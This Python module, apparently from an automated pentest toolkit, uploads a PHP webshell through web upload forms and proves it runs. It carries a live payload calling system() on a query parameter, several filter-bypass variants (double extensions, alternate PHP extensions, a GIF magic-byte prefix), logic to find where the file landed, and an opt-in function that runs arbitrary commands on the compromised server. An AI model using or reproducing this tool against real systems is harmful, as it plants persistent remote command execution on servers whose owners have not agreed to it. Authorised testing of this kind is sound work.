"""Upload-based webshell delivery: bypass matrix -> land -> prove execution.

``file-upload`` answers "does the server accept a .php file?".  That is a
finding, not access.  This module takes the next step and tries to actually
turn an upload form into a working shell:

1. **Upload** one of several payload variants (extension, Content-Type and
   magic-byte combinations), because filters usually block only one dimension.
2. **Locate** where the file landed: parse the response for a URL/path, then
   fall back to common upload directories.
3. **Prove** execution by requesting the file with ``?c=echo <marker>`` and
   looking for the marker in the body.

Only the marker round-trip counts as success.  A 200 response to the upload
request proves nothing -- that is exactly the false positive ``file-upload``
leaves on the table.

Nothing here executes a dangerous command by default: the proof is an ``echo``
of a random marker, and ``exec_cmd`` is opt-in.
"""

from __future__ import annotations

import json
import random
import re
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Sequence
from urllib.parse import urljoin, urlparse

import requests

from tools.log_utils import get_logger
from tools.settings import settings

logger = get_logger("upload_shell")

MARKER = "aimyupl"

# The marker is assembled from fragments so the file *source* never contains the
# plaintext marker.  Otherwise a server that stores the upload without running it
# would echo the marker back as text and look exploited (that is exactly the
# false positive this proof exists to avoid).
PHP_TEMPLATE = "<?php echo '{p1}'.'{p2}'.'{num}'; if(isset($_GET['c'])){{system($_GET['c']);}} ?>"


@dataclass
class Technique:
    name: str
    filename: str
    content_type: str
    prefix: bytes = b""
    raw: Optional[str] = None
    note: str = ""


@dataclass
class UploadResult:
    technique: str
    filename: str
    status: int
    candidates: List[str] = field(default_factory=list)
    landed: Optional[str] = None
    executed: bool = False
    output: str = ""


def _marker() -> str:
    return "%s%d" % (MARKER, random.randint(100000, 999999))


def _techniques(ext: str = "php") -> List[Technique]:
    """Ordered by how often the combination slips past a naive filter."""
    return [
        Technique("plain", "aimy.%s" % ext, "application/x-php", note="no filter at all"),
        Technique("double_ext", "aimy.%s.jpg" % ext, "image/jpeg", note="last-ext check"),
        Technique("alt_ext_phtml", "aimy.phtml", "application/x-php", note="php in phtml"),
        Technique("alt_ext_php5", "aimy.php5", "application/x-php", note="php5 handler"),
        Technique("alt_ext_pht", "aimy.pht", "application/x-php", note="pht handler"),
        Technique(
            "gif_magic",
            "aimy.%s.gif" % ext,
            "image/gif",
            prefix=b"GIF89a;\n",
            note="magic-byte check reads only the head",
        ),
    ]


_USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"


def parse_form(html: str, base_url: str) -> List[dict]:
    """Return upload forms found in a page: action, method, file field, fields."""
    forms = []
    for block in re.findall(r"<form[^>]*>.*?</form>", html or "", re.I | re.S):
        action = re.search(r'action=["\']([^"\']*)["\']', block, re.I)
        method = (re.search(r'method=["\']([^"\']*)["\']', block, re.I) or [None, "post"])[1]
        file_fields = re.findall(r'<input[^>]+type=["\']file["\'][^>]*>', block, re.I)
        names = []
        for item in file_fields:
            name = re.search(r'name=["\']([^"\']+)["\']', item, re.I)
            if name:
                names.append(name.group(1))
        if not names:
            continue
        others = re.findall(
            r'<input[^>]+type=["\'](?:hidden|text)["\'][^>]*name=["\']([^"\']+)["\'][^>]*>',
            block,
            re.I,
        )
        forms.append(
            {
                "action": urljoin(base_url, action.group(1)) if action else base_url,
                "method": (method or "post").upper(),
                "file_fields": names,
                "fields": others,
            }
        )
    return forms


_URL_RE = re.compile(r'https?://[^\s"\'<>\\]+\.(?:php\d?|phtml|pht|jsp|aspx?|gif|jpg|png)')
_REL_RE = re.compile(r'["\'](/?[A-Za-z0-9_\-./]+\.(?:php\d?|phtml|pht|jsp|aspx?))["\']')
_JSON_KEYS = ("url", "path", "file", "filename", "location", "src", "link")


def _candidates_from_response(text: str, filename: str, base_url: str) -> List[str]:
    """Everything that looks like where the file landed, best first."""
    found: List[str] = []

    def _add(value: str) -> None:
        if not value:
            return
        absolute = urljoin(base_url, value) if not value.startswith("http") else value
        if absolute not in found:
            found.append(absolute)

    try:
        payload = json.loads(text)
    except ValueError:
        payload = None
    if isinstance(payload, dict):
        for key in _JSON_KEYS:
            value = payload.get(key)
            if isinstance(value, str) and value:
                _add(value)
        data = payload.get("data")
        if isinstance(data, dict):
            for key in _JSON_KEYS:
                value = data.get(key)
                if isinstance(value, str) and value:
                    _add(value)

    for match in _URL_RE.findall(text or ""):
        _add(match)
    for match in _REL_RE.findall(text or ""):
        _add(match)

    parsed = urlparse(base_url)
    root = "%s://%s/" % (parsed.scheme, parsed.netloc)
    lowered = (text or "").lower()
    # Only guess a directory when the response actually mentions it.  Blind
    # guessing walks into files another run uploaded earlier and reports them
    # as this upload's shell.
    for directory in ("uploads/", "upload/", "files/", "images/", "static/", "media/", "tmp/"):
        if directory in lowered:
            _add(root + directory + filename)

    return found


def _upload(
    sess: requests.Session,
    action: str,
    field_name: str,
    technique: Technique,
    payload: str,
    extra_fields: Optional[Dict[str, str]],
    timeout: float,
) -> Optional[requests.Response]:
    body = payload.encode()
    if technique.prefix and technique.raw is None:
        body = technique.prefix + body
    files = {field_name: (technique.filename, body, technique.content_type)}
    try:
        return sess.post(
            action,
            files=files,
            data=extra_fields or {},
            timeout=timeout,
            allow_redirects=False,
        )
    except Exception as exc:
        logger.debug("upload %s failed: %s", technique.name, exc)
        return None


def _probe(sess: requests.Session, candidate: str, marker: str, timeout: float) -> str:
    """Return the body when the marker comes back, otherwise an empty string."""
    try:
        resp = sess.get(candidate, params={"c": "echo %s" % marker}, timeout=timeout)
    except Exception as exc:
        logger.debug("probe %s failed: %s", candidate, exc)
        return ""
    if marker in (resp.text or ""):
        return resp.text
    return ""


def check(
    url: str,
    param: str = "",
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
    action: str = "",
    extra_fields: Optional[Dict[str, str]] = None,
    upload_dirs: Optional[Sequence[str]] = None,
    exec_cmd: str = "",
    max_techniques: int = 6,
) -> dict:
    """Try the upload bypass matrix and prove execution with a marker echo."""
    sess = sess or requests.Session()
    sess.headers.setdefault("User-Agent", _USER_AGENT)
    if settings.verify_ssl:
        sess.verify = True

    result: dict = {
        "success": False,
        # Every detector in this toolkit reports ``vulnerable``; the bench,
        # the orchestrator and the reporter all read that key.
        "vulnerable": False,
        "type": "upload_shell",
        "shell_url": None,
        "technique": None,
        "filename": None,
        "field": None,
        "output": "",
        "attempts": [],
        "notes": [],
        "confidence_score": 0.0,
    }

    targets: List[dict] = []
    if action:
        targets.append(
            {
                "action": action,
                "file_fields": [param or "file"],
                "fields": [],
            }
        )
    else:
        try:
            page = sess.get(url, timeout=timeout).text
        except Exception as exc:
            result["notes"].append("page fetch failed: %s" % str(exc)[:120])
            return result
        targets = parse_form(page, url)
        if not targets:
            targets.append({"action": url, "file_fields": [param or "file"], "fields": []})
            result["notes"].append("no <form type=file> found; using the URL as the action")

    attempts = 0
    for target in targets:
        for field_name in target["file_fields"]:
            for technique in _techniques()[:max_techniques]:
                attempts += 1
                digits = str(random.randint(100000, 999999))
                marker = "%s%s" % (MARKER, digits)
                payload = PHP_TEMPLATE.format(p1="aimy", p2="upl", num=digits)
                if technique.raw is not None:
                    payload = technique.raw
                resp = _upload(
                    sess,
                    target["action"],
                    field_name,
                    technique,
                    payload,
                    extra_fields,
                    timeout,
                )
                if resp is None:
                    continue
                if resp.status_code >= 400:
                    # A rejected upload cannot be a shell; do not probe paths
                    # that might belong to an earlier, accepted attempt.
                    result["attempts"].append(
                        {
                            "technique": technique.name,
                            "filename": technique.filename,
                            "status": resp.status_code,
                            "candidates": 0,
                            "landed": None,
                        }
                    )
                    continue

                candidates = _candidates_from_response(
                    resp.text or "", technique.filename, target["action"]
                )
                for extra_dir in upload_dirs or []:
                    base = target["action"].rstrip("/") + "/"
                    candidates.append(
                        urljoin(base, "%s/%s" % (extra_dir.strip("/"), technique.filename))
                    )

                landed = None
                output = ""
                for candidate in candidates[:12]:
                    output = _probe(sess, candidate, marker, timeout)
                    if output:
                        landed = candidate
                        break

                result["attempts"].append(
                    {
                        "technique": technique.name,
                        "filename": technique.filename,
                        "status": resp.status_code,
                        "candidates": len(candidates),
                        "landed": landed,
                    }
                )
                if landed:
                    result.update(
                        {
                            "success": True,
                            "vulnerable": True,
                            "shell_url": landed,
                            "technique": technique.name,
                            "filename": technique.filename,
                            "field": field_name,
                            "output": output[:300],
                            "confidence_score": 0.95,
                        }
                    )
                    if exec_cmd:
                        result["command_output"] = _exec(sess, landed, exec_cmd, timeout)
                    return result

                if resp.status_code in (401, 403):
                    result["notes"].append(
                        "blocked with %d on %s" % (resp.status_code, technique.name)
                    )
                    break

    result["notes"].append("%d upload attempts, none proved execution" % attempts)
    return result


def _exec(sess: requests.Session, shell_url: str, command: str, timeout: float) -> str:
    try:
        resp = sess.get(shell_url, params={"c": command}, timeout=timeout)
        return (resp.text or "")[:500]
    except Exception as exc:
        logger.debug("command execution failed: %s", exc)
        return ""


def check_simple(url: str, param: str = "file", sess=None, timeout: float = 10.0) -> dict:
    """Signature-compatible wrapper for the data-driven dispatcher."""
    return check(url, param=param, sess=sess, timeout=timeout)


__all__ = ["MARKER", "Technique", "parse_form", "check", "check_simple"]
